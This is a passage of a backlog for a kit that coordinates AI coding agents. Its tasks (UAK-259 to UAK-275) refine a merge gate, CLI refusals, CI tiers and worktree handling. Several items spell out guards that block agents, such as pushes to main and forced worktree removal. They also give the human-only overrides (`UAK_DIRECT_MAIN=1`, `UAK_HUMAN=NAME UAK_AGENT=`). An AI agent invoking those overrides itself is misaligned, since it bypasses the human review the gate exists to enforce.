`kit_update`), for a machine with every tool and the newest kit, `uak next` prints what it prints today
- **Tests:** next_prefers_a_task_whose_tools_are_here, next_names_a_missing_verify_tool, next_says_a_newer_kit_once_a_day, an_offline_next_says_nothing_about_the_kit, next_json_carries_machine_notes
- **Verify:** `python3 kit/.uak/tests/test_next_machine_notes.py && python3 kit/.uak/tests/test_start_version_gate.py`
- **Next step:** the offer loop of `coord_next` in kit/.uak/bin/uak-coordination (after UAK-243); `vnum` and the tag lookup of kit/.uak/bin/start; `start_next_inbox` in kit/.uak/bin/hook shows `uak next --full`

## UAK-259 · An update names the kit files a project changed before it replaces them

- **Type:** bug
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-246
- **Paths:** install.sh, kit/.uak/tests/test_update_local_patches.py, kit/.uak/tests/timings/test_update_local_patches.txt
- **Reads:** scripts/kit_hashes.py, kit/.uak/bin/start, kit/.uak/tests/test_install_light.py
- **Test-First:** yes
- **Acceptance:** the iPhone project patched its copy of `.uak/bin/lib/tests.sh` ("kit: reconocer pruebas de Swift", v6.9.0); the next `install.sh --update` removes `.uak/bin`, `docs`, `modes`, `templates`, `settings` and `stacks` and copies them again (read in install.sh, 2026-12-03), and the patch is gone without a word. After: before it removes them, the update compares each of their files with the version the project's `.uak/VERSION` shipped and names each file that differs, the shipped version is read from a manifest the install writes (`.uak/MANIFEST`: the Git blob hash of each file it placed under those folders) and, for a project installed before the manifest, from the kit clone's tag of that version when the clone has it; when neither exists the update says in one line that it cannot tell, before a changed file is replaced, its diff against the shipped version goes to `.uak/local-patches/<old version>-<date>.patch` (the whole file when no shipped version is known), and the update prints the files and the command that applies the patch again (`git apply --3way …`). It never stops the update, `smoke-project` and `.smoke-project.provenance` are kept as today, and an update of an unchanged install prints nothing new (test_install_light.py passes unchanged)
- **Tests:** an_update_names_a_patched_kit_file, the_patch_is_saved_before_the_replace, an_unpatched_update_is_quiet, an_install_without_manifest_says_it_cannot_tell
- **Verify:** `python3 kit/.uak/tests/test_update_local_patches.py && python3 kit/.uak/tests/test_install_light.py`
- **Next step:** the loop `for part in bin docs modes templates settings stacks` of install.sh, after `kit_snapshot > "$keep/kit-before"`

## UAK-260 · `integrate` and PROTOCOL.md say the same about work merged outside the gate

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-243
- **Paths:** kit/.uak/bin/lib/done.sh#integrate_normal,#integrate_mutate, kit/.uak/docs/PROTOCOL.md, kit/.uak/tests/test_integrate_outside_truth.py, kit/.uak/tests/timings/test_integrate_outside_truth.txt
- **Reads:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/tests/test_integrate_outside.py, kit/.uak/tests/test_integrate_unreviewed.py
- **Test-First:** yes
- **Acceptance:** 11 lines "Missing verifiable approval on claims" at `integrate` in 3 harvested repositories, and an agent's note (v6.9.0, 2026-12-02): "PROTOCOL.md says any identity records a REVIEW task merged outside the gate with Approval none, but integrate refused it". The engine refuses an agent there and accepts a human (`integrate_mutate`: "Unreviewed work under review is a human's to record"). After: the bullet "Work that reached the base outside the gate" of PROTOCOL.md says what the engine does: a task in REVIEW with no approval is recorded by a human (in marathon with `--reason`); a task never claimed, and a claimed task by its owner, as today. The engine's rule does not change: an agent still cannot record unreviewed work of a task in REVIEW, each refusal of that case prints the human's command whole: the task, `--integrated <SHA>` when the merge commit on the base is found, and `--reason "…"` in marathon (`UAK_HUMAN=NAME UAK_AGENT= bash .uak/bin/uak integrate ID --integrated SHA --reason "…"`); the approve command it prints today keeps the merged SHA, what `integrate` records and refuses is unchanged in every case of test_integrate_outside.py and test_integrate_unreviewed.py, and the first words of each refusal stay
- **Tests:** the_refusal_prints_the_humans_whole_command, protocol_matches_the_engine_for_review_without_approval
- **Verify:** `python3 kit/.uak/tests/test_integrate_outside_truth.py && python3 kit/.uak/tests/test_integrate_outside.py`
- **Next step:** `INT_WHY` in `integrate_normal` and the two `conflict` lines of `integrate_mutate` that name a human, in kit/.uak/bin/lib/done.sh; the bullet of kit/.uak/docs/PROTOCOL.md under the `who` block

## UAK-261 · Two reasons of the gate say the way out: a rewritten base, and no product smoke

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/review-merge.sh#rm_cand_merge,#rm_prepare_candidate, kit/.uak/tests/test_gate_reasons_way_out.py, kit/.uak/tests/timings/test_gate_reasons_way_out.txt
- **Reads:** kit/.uak/bin/lib/smoke-init.sh, kit/.uak/bin/start
- **Test-First:** yes
- **Acceptance:** an agent's note (v6.9.0, 2026-12-01): "merge of an approved task falls to MERGE_HUMAN with 'Task-Base not available' after rewriting the base branch's history". The reason names nothing else. After: when the recorded Task-Base is not in the fetched history, the reason says so with its short SHA, that the base's history no longer holds it (rewritten or force-pushed), and the way out: the owner merges the new base into the branch and hands it in again for a new review. The gate does not compute another Task-Base itself (Left for later), "merge gate sends every PR to the human because .uak/bin/smoke-project does not exist and setup never asked for it" (v6.7.0, 2026-11-21). After: when the smoke fails because the base has no `.uak/bin/smoke-project`, the reason says so and prints the `init-smoke` line `uak start` prints for this project (`smoke-init.sh suggest`), and that a human commits it to the base; a smoke that fails for any other cause keeps today's reason, in both cases the gate decides exactly as before (the merge still goes to the human), and the first words of each reason stay
- **Tests:** a_lost_task_base_names_the_way_out, a_missing_smoke_project_names_init_smoke
- **Verify:** `python3 kit/.uak/tests/test_gate_reasons_way_out.py`
- **Next step:** the `Task-Base not available` line of `rm_cand_merge` and the `rm_run_smoke` line of `rm_prepare_candidate` in kit/.uak/bin/lib/review-merge.sh

## UAK-262 · `tokens --publish` tells "no claims branch" from "could not reach", and stops repeating

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/tokens, kit/.uak/tests/test_tokens_publish_reach.py, kit/.uak/tests/timings/test_tokens_publish_reach.txt
- **Reads:** kit/.uak/bin/hook, kit/.uak/tests/test_tokens_coverage.py
- **Test-First:** yes
- **Acceptance:** 8 lines "no claims branch to publish to" in 5 harvested repositories (2026-12-03), written again at every Stop hook; `publish_rows` says it for any failure of `ls-remote`, with no credentials or no network too (read 2026-12-03). After: an absent branch (`ls-remote --exit-code` exit 2) is "no claims branch"; any other failure says the remote could not be reached and prints git's first error line, after a failure to reach the remote, the quiet publish of the Stop hook (`tokens --publish --quiet`) does not try again on this clone for 24 hours (a stamp in the git directory) and writes no black box line in that time; a `tokens --publish` without `--quiet` tries at once, with the remote reachable, what is published and printed is as today (test_tokens_coverage.py passes unchanged)
- **Tests:** an_unreachable_remote_is_not_a_missing_branch, a_failed_publish_backs_off_for_a_day, a_person_publish_tries_at_once
- **Verify:** `python3 kit/.uak/tests/test_tokens_publish_reach.py`
- **Next step:** the `ls-remote` line of `publish_rows` and the `if [ "$publish" = yes ]` block of kit/.uak/bin/tokens

## UAK-263 · A wrong command or flag points at what exists

- **Type:** improvement
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/hints.sh#unknown_hint,#unexpected_arg, kit/.uak/bin/lib/claim.sh#claim_args_check, kit/.uak/tests/test_unknown_command_hints.py, kit/.uak/tests/timings/test_unknown_command_hints.txt
- **Reads:** kit/.uak/bin/lib/commands.tsv, kit/.uak/bin/uak, kit/.uak/tests/test_cli_spelling_hints.py
- **Test-First:** yes
- **Acceptance:** in the harvest of 2026-12-03, `uak wt` was answered "Unknown command: wt … Did you mean: up" 10 times and `uak cli` "Did you mean: claim" twice. After: a name that is a script of `.uak/bin` and not a uak command is answered with that script (`bash .uak/bin/wt new ID`, `bash .uak/bin/smoke`), never with an unrelated command; `uak cli` says `uak help` lists the commands, `uak claim ID` without `--branch` and `--worktree` says, after today's words, that a task is started with `bash .uak/bin/wt new ID`, which claims it, "Unexpected argument: --agents (quote multi-word values …)": for a word that starts with `-` the hint says it is not a flag of that command and prints the command's usage line; the quoting hint stays for a bare word, the first words, exit codes and UAK_CODE of these errors are unchanged, and the cases of test_cli_spelling_hints.py pass unchanged
- **Tests:** a_kit_script_name_points_at_the_script, claim_without_flags_points_at_wt_new, an_unknown_flag_prints_the_usage
- **Verify:** `python3 kit/.uak/tests/test_unknown_command_hints.py && python3 kit/.uak/tests/test_cli_spelling_hints.py`
- **Next step:** `unknown_hint` and `unexpected_arg` in kit/.uak/bin/lib/hints.sh; `claim_args_check` in kit/.uak/bin/lib/claim.sh

## UAK-264 · Three refusals name what they refused and the way on

- **Type:** improvement
- **Priority:** P2
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/core.sh#identity, kit/.uak/bin/lib/tx.sh#require_owner, kit/.uak/bin/lib/backlog.sh#backlog_read_note, kit/.uak/tests/test_refusals_name_value.py, kit/.uak/tests/timings/test_refusals_name_value.txt
- **Reads:** kit/.uak/bin/lib/claim.sh, kit/.uak/bin/lib/plan.sh, kit/.uak/bin/lib/done.sh, kit/.uak/templates/PROJECT.marathon.md
- **Test-First:** yes
- **Acceptance:** "Identity: use letters, digits, dot, dash or underscore." (harvest, v6.13.0, 2026-12-03, on `claim` and `status`) says neither the value refused nor where it came from. After: it prints the value (quoted, a control character shown as `?`, cut at 40 characters) and its source (`UAK_AGENT`, `uak.agent` of the git config, or `UAK_HUMAN`), `uak done`, `heartbeat` or `log` after the claim's lease ran out says "has no active claim" with no word that it expired. After: when the task's record shows that this identity held it and the lease ended, the refusal says the lease ended, when, and the command that takes the task again, in marathon with `Plan-Channel: main` and an empty backlog, a solo agent cannot claim a first task until a human pushes a plan to main, and the refusal ("ID is not in TASKS.md … ask whoever ran uak plan …") does not say so. After: when the channel is main and the backlog read holds no task, the note says that a plan reaches agents only through main, that a human publishes it, and the command (as plan.sh runs it), the first words, exit codes and UAK_CODE of the three errors are unchanged
- **Tests:** an_invalid_identity_shows_the_value_and_source, an_expired_claim_says_it_expired, an_empty_main_channel_says_a_human_publishes
- **Verify:** `python3 kit/.uak/tests/test_refusals_name_value.py`
- **Next step:** `identity` in kit/.uak/bin/lib/core.sh; `require_owner` in kit/.uak/bin/lib/tx.sh; `backlog_read_note` in kit/.uak/bin/lib/backlog.sh

## UAK-265 · The refused first push of the install says who pushes it

- **Type:** improvement
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/guard#push_base_msg, kit/.uak/tests/test_guard_setup_push.py, kit/.uak/tests/timings/test_guard_setup_push.txt
- **Reads:** kit/.githooks/pre-push, kit/.githooks/pre-commit, kit/.uak/bin/lib/setup.py, kit/.uak/bin/lib/review-merge.sh
- **Test-First:** yes
- **Acceptance:** the first push of the install to main is refused by the kit's own guard with "a push to main skips the merge gate. Push your feat/ branch; bash .uak/bin/uak merge ID lands it on main." (4 lines in the harvest of 2026-12-03); in one project 69 minutes passed before the setup commit landed (the cause of the delay is a guess). That advice names a task and a merge that do not exist yet. After: when the project's backlog has no task heading yet (the case pre-commit already treats as setup), the refusal says the kit's setup is pushed by a person from their own terminal (`UAK_DIRECT_MAIN=1 git push origin main`) or by the setup page's "Publish the kit to main"; with tasks, today's words, an agent's push to main is refused in every case, with tasks or without: a table test of `git push origin main`, `git push -u origin main`, `git push origin HEAD:main` and the pre-push path `guard push-ref refs/heads/main`; no command that passed before is refused
- **Tests:** a_setup_push_names_the_human_way, an_agent_push_to_main_is_refused_with_or_without_tasks
- **Verify:** `python3 kit/.uak/tests/test_guard_setup_push.py`
- **Next step:** `push_base_msg` in kit/.uak/bin/guard (called by `check_bash` and by `push-ref`)

## UAK-266 · The design steps run on Python 3.8 and 3.9

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/gallery_pick.py#serve_foreground, kit/.uak/bin/lib/design_prior.py#main, kit/.uak/bin/lib/setup.py#write_launcher, kit/.uak/tests/test_python38_compat.py, kit/.uak/tests/timings/test_python38_compat.txt
- **Reads:** kit/.uak/bin/design, kit/.uak/bin/uak-mcp
- **Test-First:** yes
- **Acceptance:** "design pick fails on python 3.9: write_text newline kwarg" (v6.7.0, 2026-11-21). `Path.write_text(newline=)` exists from Python 3.10, and three places use it (`serve_foreground` in gallery_pick.py, `main` in design_prior.py, `write_launcher` in setup.py; read 2026-12-03), while the kit says Python 3.8+. After: the three write LF through `open(…, "w", encoding="utf-8", newline="\n")`, and the bytes written are the same as today, a test reads every Python file of `kit/.uak/bin` and its `lib` (uak-mcp too) and fails, naming file and line, on a call 3.8 lacks from a short list: `write_text` or `read_text` with `newline=`, `str.removeprefix` and `removesuffix`, a `match` statement, `zip(strict=)`, a `X | Y` type outside an annotation, the Playwright check is UAK-255's
- **Tests:** no_kit_python_calls_a_310_only_api, design_writes_lf_as_before
- **Verify:** `python3 kit/.uak/tests/test_python38_compat.py`
- **Next step:** the `write_text` lines of the three functions

## UAK-267 · `smoke` leaves out a kit test whose helper is not installed

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/smoke, kit/.uak/tests/test_smoke_leftover_kit_test.py, kit/.uak/tests/timings/test_smoke_leftover_kit_test.txt
- **Reads:** install.sh, kit/.uak/bin/lib/tests.sh, kit/.uak/tests/test_smoke_affected.py
- **Test-First:** yes
- **Acceptance:** "smoke --affected fails in an installed project: the one kit test under .uak/tests imports the helper test_hack, which is not installed (ModuleNotFoundError)" (v6.9.0, 2026-12-02). A light install keeps a kit test the project edited (`prune_known` in install.sh) but not `test_hack.py`, and smoke runs every `.uak/tests/test_*.py` once the folder exists, so the merge gate's smoke fails on it too. After: a test file that imports `test_hack` while `.uak/tests/test_hack.py` is absent is left out of the run with one line naming it and why (a kit test kept by the light install; the kit's suite runs in the kit's repository); `--affected` makes the same choice, a project's own test file that fails to import for any other reason still fails the smoke, in the kit's repository and after `install.sh --with-tests` (test_hack.py present) the same files run as today (test_smoke_affected.py passes unchanged)
- **Tests:** a_kept_kit_test_without_its_helper_is_left_out, a_projects_broken_import_still_fails
- **Verify:** `python3 kit/.uak/tests/test_smoke_leftover_kit_test.py && python3 kit/.uak/tests/test_smoke_affected.py`
- **Next step:** the `tests=$(LC_ALL=C ls -1 .uak/tests …)` line of kit/.uak/bin/smoke

## UAK-268 · `uak lint` stays linear on a large backlog

- **Type:** bug
- **Priority:** P2
- **Estimate:** 4 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/lint.sh#lint_verify_scaffold,#lint_verify_syntax,#lint_reads,#lint_tests_named, kit/.uak/tests/test_lint_large_backlog.py, kit/.uak/tests/timings/test_lint_large_backlog.txt
- **Reads:** kit/.uak/bin/lib/backlog.sh, kit/.uak/tests/test_lint_paths_hint.py
- **Test-First:** yes
- **Acceptance:** "uak lint did not finish in 25 min on Git Bash with a 134-task backlog: the nested task-by-task loop forks per pair" (v6.9.0, 2026-12-01). `lint_verify_scaffold` runs, for each task whose Verify needs a project file, `task_field` (one awk over the whole backlog) for every other task, and the other checks run `task_field` once per task (read 2026-12-03). After: each of these checks reads the backlog in one pass; the processes lint starts grow at most linearly with the tasks: the test counts them with a wrapper on PATH for 20 and 160 tasks and fails when the ratio is over 10, so it does not depend on the machine's speed, lint prints the same lines in the same order as today for the backlogs of the existing lint tests and for this repository's own backlog (the hand-in shows the diff, empty), `owner_conflicts` (backlog.sh) is measured too; if it is a cost, the hand-in says so and it is an amend
- **Tests:** lint_processes_grow_linearly, lint_output_is_unchanged
- **Verify:** `python3 kit/.uak/tests/test_lint_large_backlog.py && python3 kit/.uak/tests/test_lint_paths_hint.py`
- **Next step:** the nested `for t in …` of `lint_verify_scaffold` in kit/.uak/bin/lib/lint.sh

## UAK-269 · `uak skill remove` takes a skill out and keeps it out

- **Type:** feature
- **Priority:** P2
- **Estimate:** 3 h
- **Depends on:** UAK-259
- **Paths:** kit/.uak/bin/skill, install.sh#ext_fetch, kit/.uak/tests/test_skill_remove.py, kit/.uak/tests/timings/test_skill_remove.txt
- **Reads:** kit/.uak/settings/external-skills.tsv, kit/.uak/bin/doctor, kit/.uak/tests/test_external_skills.py
- **Test-First:** yes
- **Acceptance:** "removing an unwanted external skill: no uak command; doctor then warns it is missing and every install --update fetches it again" (v6.9.0, 2026-12-01). After: `bash .uak/bin/uak skill remove NAME` removes the skill's folders (`.claude/skills/NAME`, `.agents/skills/NAME`), adds NAME to `.uak/skills-removed` (one name per line, kept by every update) and says to commit both, `install.sh --update` skips a name of that file in `ext_fetch` with one line; `skill add NAME` takes the name out of the file and installs the skill again; doctor's side is UAK-255's, only a skill of the kit or of external-skills.tsv is removed by name; a team's own skill folder is refused with that reason, and a name with `/`, `..` or a leading dot is refused as `add` refuses it
- **Tests:** skill_remove_records_the_opt_out, an_update_does_not_fetch_a_removed_skill, skill_add_takes_it_back, a_teams_own_skill_is_not_removed
- **Verify:** `python3 kit/.uak/tests/test_skill_remove.py && python3 kit/.uak/tests/test_external_skills.py`
- **Next step:** the argument check of kit/.uak/bin/skill (`add` only today); `ext_fetch` in install.sh

## UAK-270 · `wt review ID` makes and removes the review checkout

- **Type:** feature
- **Priority:** P2
- **Estimate:** 4 h
- **Depends on:** UAK-248
- **Paths:** kit/.uak/bin/wt, kit/.uak/bin/guard#check_bash, kit/.claude/agents/uak-reviewer.md, kit/.codex/agents/uak-reviewer.toml, kit/.cursor/agents/uak-reviewer.md, kit/.gemini/agents/uak-reviewer.md, kit/.uak/tests/test_wt_review.py, kit/.uak/tests/timings/test_wt_review.txt
- **Reads:** scripts/gen_harness.py, kit/.uak/bin/lib/status.sh, kit/.uak/tests/test_wt_refused_identity.py
- **Test-First:** yes
- **Acceptance:** in the harvest of 2026-12-03, `git worktree add` by hand in 10 notes of 7 repositories and `worktree remove --force` blocked 12 times in 5; the kit's reviewer agent itself says `git worktree add -q ../review-ID origin/<branch>`, and an agent's note asks for `wt review ID`. After: `bash .uak/bin/wt review ID` makes a detached checkout of the task's handed-in SHA (the one `uak status --task ID` names) next to the task worktrees, links the dependencies where `wt new` links them, and prints its path and the command that removes it; `wt review ID --rm` removes it as `wt rm --review PATH` does today, the guard's refusal of `worktree remove --force` names `bash .uak/bin/wt rm --review PATH` with the path of the refused command filled in; `worktree remove --force` is refused in every form it is refused today, the reviewer agent of the four harnesses says `wt review ID` (the Codex, Cursor and Gemini files regenerated by `python3 scripts/gen_harness.py`), the refusals "--agent: letters, digits, dot, dash or underscore only." and "--human: …" of `wt` show the value refused, as UAK-264 does for the identity of `uak`
- **Tests:** wt_review_makes_a_checkout_of_the_handed_in_sha, wt_review_rm_removes_it, the_force_refusal_names_the_path, wt_shows_a_refused_agent_value
- **Verify:** `python3 kit/.uak/tests/test_wt_review.py`
- **Next step:** the `rm)` branch of kit/.uak/bin/wt (the `--review` case); the `*git*worktree*remove*` rule of `check_bash` in kit/.uak/bin/guard; step 4 of kit/.claude/agents/uak-reviewer.md

## UAK-271 · A venue's network is said to be the network

- **Type:** improvement
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/tx.sh#fresh_state, kit/.uak/bin/lib/net.sh#new:net_unreachable_hint, kit/.uak/tests/test_network_unreachable.py, kit/.uak/tests/timings/test_network_unreachable.txt
- **Reads:** kit/.uak/bin/lib/status.sh, kit/.uak/bin/uak
- **Test-First:** yes
- **Acceptance:** "Remote unreachable (3 tries). ssh: connect to host github.com port 22: Connection refused" (or "timed out"): 13 lines in 4 harvested repositories (2026-12-03), on `digest`, `tick`, `inbox`, `checkpoint`, `followup` and `away`. After: the error says, after today's words, that the network cannot reach the remote and the kit is not broken, and which work goes on offline (editing and committing in the worktree, and what else the hand-in finds), when git's error is ssh on port 22 refused or timed out, it gives the two ways over port 443, common on university networks: `git remote set-url origin https://github.com/OWNER/REPO.git` with the owner and repository read from the remote URL, or `ssh.github.com` on port 443 in `~/.ssh/config`; a remote that is not GitHub gets the sentence without the GitHub commands, UAK_CODE `remote-unreachable`, the first words and the three tries are unchanged
- **Tests:** an_ssh_port_22_failure_names_https, the_unreachable_error_says_it_is_the_network
- **Verify:** `python3 kit/.uak/tests/test_network_unreachable.py`
- **Next step:** the `Remote unreachable` line of `fresh_state` in kit/.uak/bin/lib/tx.sh

## UAK-272 · CI says in one line that known-files.txt is stale and how to fix it

- **Type:** improvement
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** scripts/kit_hashes.py#main, kit/.uak/tests/test_kit_hashes_stale.py, kit/.uak/tests/timings/test_kit_hashes_stale.txt
- **Reads:** .github/workflows/test.yml, CONTRIBUTING.md
- **Test-First:** yes
- **Acceptance:** the first outside pull request (#170) added a line to `kit/.uak/settings/known-files.txt` by hand and did not run `scripts/kit_hashes.py`; the check prints its message on stderr deep in the job's log. After: `kit_hashes.py --check` prints, as its first line, and as a GitHub error annotation when `GITHUB_ACTIONS` is set (`::error file=kit/.uak/settings/known-files.txt::…`), one line: the file is stale, how many hashes are missing and how many extra, and the command that fixes it (`python3 scripts/kit_hashes.py`, then commit the file; never edited by hand), with a current file, the output and the exit code are as today, and the step of .github/workflows/test.yml is unchanged
- **Tests:** a_stale_list_says_the_fix_in_one_line, a_stale_list_is_an_annotation_in_ci, a_current_list_is_quiet_as_before
- **Verify:** `python3 kit/.uak/tests/test_kit_hashes_stale.py`
- **Next step:** the `--check` branch of `main` in scripts/kit_hashes.py

## Left for later

- F5: `design-lint` reads web files only; a reader for SwiftUI is new work, too big for v7.0. The project's workaround (`UI-Paths: -`) keeps working, and UAK-257 lets it keep its screenshots at the widths it has.
- G2: `Subagents-Per-Session: 30` blocked an evaluation round, and only a human editing PROJECT.md lifts it. How a hard cap is lifted for a planned round is the human's decision about the gate.
- H: the dashboard card that shows the kit's version gap. It is page work that goes through the design chain; the session start and `uak next` (UAK-258) reach people first.
- I: letting an agent record a task in REVIEW merged on the forge with no approval, as PROTOCOL.md says today. It is the human's decision; UAK-260 makes the document say what the engine does.
- I: the gate computing a new Task-Base from the merge base after the base's history was rewritten. It changes what the gate proves, so the human decides; UAK-261 says what happened and the way out.
- J2: the setup page asking for the product check and running `init-smoke`. It is page work; `uak start` already lists it and UAK-261 puts the command in the gate's reason.
- M: CONTRIBUTING.md and the pull request template (what an outside contributor can run). The maintainer is rewriting them now; UAK-272 is the CI side.
- A: Codex, Cursor and Gemini settings that drop their own co-author or "Generated with" line. UAK-246 finds whether a project file exists for each; changing those files is a later task, and UAK-247 to UAK-249 refuse the lines whatever the harness.
- A: a squash option for `uak merge` (docs/blackbox/chilangaton-2026-10.md row 9) is a decision about how the gate merges; UAK-247 stops the line before a push, so no history needs rewriting.
## UAK-273 · A push that changes only documents runs the checks, not the matrix

- **Type:** improvement
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** None
- **Paths:** .github/workflows/test.yml, scripts/ci_select.py#decide,#matrices,#report,#github_output,#plan_issue,#cmd_issue,#main,#new:docs_only,#new:DOC_PATHS, AGENTS.md, kit/.uak/tests/test_ci_docs_only.py, kit/.uak/tests/timings/test_ci_docs_only.txt
- **Reads:** scripts/kit_lint.py, scripts/kit_hashes.py, scripts/gen_harness.py, kit/.uak/bin/lib/tests.sh, kit/.uak/tests/test_ci_tiers.py, kit/.uak/tests/test_ci_shards.py, kit/.uak/tests/test_readme.py
- **Test-First:** yes
- **Acceptance:** every push to main starts the whole matrix, 24 jobs on Linux, macOS and Windows, a plan or a `.md` included: `decide` gives `full` to every push of main that no train candidate tested, and a push has no list of changed files (`changed = []` in `main`; read 2026-12-03). On 2026-12-02 five such runs queued in one afternoon, and no merge lands while main is not green. After: a push of main, and a pull request, whose every changed file is a document run tier `docs`: discover and one Linux job that runs `scripts/kit_lint.py` (it checks the pages with `gen_pages.py --check`), `scripts/kit_hashes.py --check` and `scripts/gen_harness.py --check`; no suite and no Windows job. `ci` passes when discover and that job succeeded (the gate is told what the tier planned, as for `tested`), a document is a file under `docs/` or a `*.md` at the top of the repository that no test file and no check of kit_lint reads. The rule asks the selector of `smoke --affected` (`_affected`): a file it answers with a test name is not a document (test_readme.py reads README.md). A test that reads such files by a glob is found by the hand-in's search, shown with its command, and the rule keeps those files out, nothing under `kit/` is ever a document: those files are installed into projects and hashed in `kit/.uak/settings/known-files.txt`, and agents and tests read `kit/AGENTS.md` and `kit/.uak/docs/*`. Nothing else outside `docs/` and the top-level `*.md` is one either (the installer, the plugin, the pages, the scripts, the tests, the examples, the workflows). One changed file that is not a document gives the tier of today; a deleted document counts as a changed document, a push's changed files are `before..after` of the event, passed to the step through `env:`, never through `${{ }}` inside `run:`. A `before` of all zeros, one that is not in the fetched history (a force push) or any failure of the diff runs the whole matrix, as today, a push of a tag, of a `uak-train/**` branch (the train's candidate is tested whole, documents or not), a manual run, the label `ci-full`, a change to the workflow or the selector, and a push of main that a candidate tested (`tested`) run what they run today, a run of tier `docs` on main never closes the issue "main is red at SHA": a push of documents on a red main leaves the code red. Only a run whose matrix ran on that code closes it (tier `full` or `tested`), the run's summary says in one line why the tier is `docs`, with the number of files; rule 8 of the root AGENTS.md says the tier in one sentence, the cases of test_ci_tiers.py and test_ci_shards.py pass unchanged
- **Tests:** a_docs_only_push_runs_the_checks_only, a_docs_only_pull_request_runs_the_checks_only, a_document_a_test_reads_keeps_the_tier, a_kit_file_is_never_a_document, a_train_candidate_of_documents_runs_whole, an_unreadable_before_runs_the_whole_matrix, the_docs_tier_turns_ci_green, a_docs_run_never_closes_the_red_main_issue
- **Verify:** `python3 kit/.uak/tests/test_ci_docs_only.py && python3 kit/.uak/tests/test_ci_tiers.py`
- **Next step:** `decide` and `main` of scripts/ci_select.py; the `pick` step, the `if:` of `suite` and `windows`, and `needs` of `ci` and `red-main` in .github/workflows/test.yml; `plan_issue` (who closes the issue)

## UAK-274 · `uak merge ID --wait` waits for the forge and lands

- **Type:** feature
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/review-merge.sh#merge_run,#new:merge_wait_run, kit/.uak/bin/uak#new:block:merge-wait-flag, kit/.uak/bin/lib/commands.tsv#new:block:cmd-merge-wait, kit/.uak/docs/CLI.md#row:merge, kit/.uak/tests/test_merge_wait.py, kit/.uak/tests/timings/test_merge_wait.txt
- **Reads:** kit/.uak/bin/lib/github.sh, kit/.uak/bin/uak-mcp, scripts/gen_registry.py, kit/.uak/tests/test_merge_train.py
- **Test-First:** yes
- **Acceptance:** with `Merge-Engine: ci` the first `uak merge ID` pushes the candidate to `uak-train/…` and answers `MERGE_WAIT ID | TRAIN: …`; the forge's runs take about 40 min, and then a person or an agent must run `uak merge ID` again by hand (2026-12-01 to 03; an agent that stops in between may never come back). After: `uak merge ID --wait` runs today's merge and, while its answer is a wait on the forge (`MERGE_WAIT ID | TRAIN: …` or `MERGE_WAIT ID | Merge-Engine ci: waiting …`), sleeps and runs it again. It stops when the merge lands (`OK merge`), goes to the human (`MERGE_HUMAN`), is sent back (`MERGE_RETURNED`) or answers any other `MERGE_WAIT` (no approval, a branch not pushed: waiting would not help). Then it prints that answer and exits with its code, each round is a new `uak merge ID` process, exactly today's. No lock, lease or temp folder is held while it sleeps: killed between rounds it leaves nothing, and killed during a round it is a killed merge of today. The next `uak merge ID` goes on as today (a test kills it in its sleep, then runs merge again), it never loops forever. It stops after `Merge-Train-Wait-Seconds` (read as the gate reads it, default 10800 s) plus one round, and after at most that many seconds divided by its interval plus two rounds, whatever the forge says. The interval is 60 s (`UAK_MERGE_WAIT_EVERY`, whole seconds of 1 or more, for tests), it prints the first answer, then a round's answer only when its first line changes, and at most one progress line every 5 min (`MERGE_WAIT ID | still waiting for the forge: N of M min`), with `Merge-Engine: human`, `--wait` runs one merge as today and says in one line that there is nothing to wait for. Without `--wait` nothing changes (lines, exit codes, records): the cases of test_merge_train.py pass unchanged. The MCP tool `uak_merge` does not pass the flag, the `merge` rows of CLI.md say the flag. The markers of the new block of commands.tsv are comment lines that every reader of the file skips (`reg_find`, `reg_usage`, gen_registry.py, uak-mcp, garden, hints.sh, tests.sh): a case reads `uak help`, `gen_registry.py --check` and uak-mcp's registry with the block in place
- **Tests:** merge_wait_lands_when_the_forge_turns_green, merge_wait_returns_at_once_without_an_approval, merge_wait_stops_at_the_train_bound, merge_wait_holds_nothing_while_it_sleeps, a_killed_wait_leaves_the_next_merge_as_today, merge_without_wait_is_unchanged, the_registry_skips_its_block_markers
- **Verify:** `python3 kit/.uak/tests/test_merge_wait.py`
- **Next step:** `merge_run` (one line) in kit/.uak/bin/lib/review-merge.sh; the `MERGE_WAIT` lines of `rm_train_ci`; `CI_HARNESS` and the fake forge of test_merge_train.py. The block of kit/.uak/bin/uak goes right after the line `MERGE_COMMIT= REVIEWER= CANCEL_REASON=` and takes `--wait` out of the arguments (a plain `if`); the block of commands.tsv goes right after the `merge` row and holds a second `merge` row (run `-`), which only adds a usage line

## UAK-275 · A task worktree keeps its agent's harness and model, and "No identity" says the fix

- **Type:** improvement
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-264
- **Paths:** kit/.uak/bin/uak-coordination#coord_who, kit/.uak/bin/lib/core.sh#identity, kit/.uak/bin/lib/hints.sh#who_hint, kit/.uak/docs/CLI.md#row:UAK_HARNESS,#new:row:UAK_MODEL,#row:no-identity, kit/.uak/tests/test_worktree_identity.py, kit/.uak/tests/timings/test_worktree_identity.txt
- **Reads:** kit/.uak/bin/uak, kit/.uak/bin/wt, kit/.uak/bin/hook, kit/.uak/bin/lib/ledger.sh, kit/.uak/tests/test_wt_refused_identity.py
- **Test-First:** yes
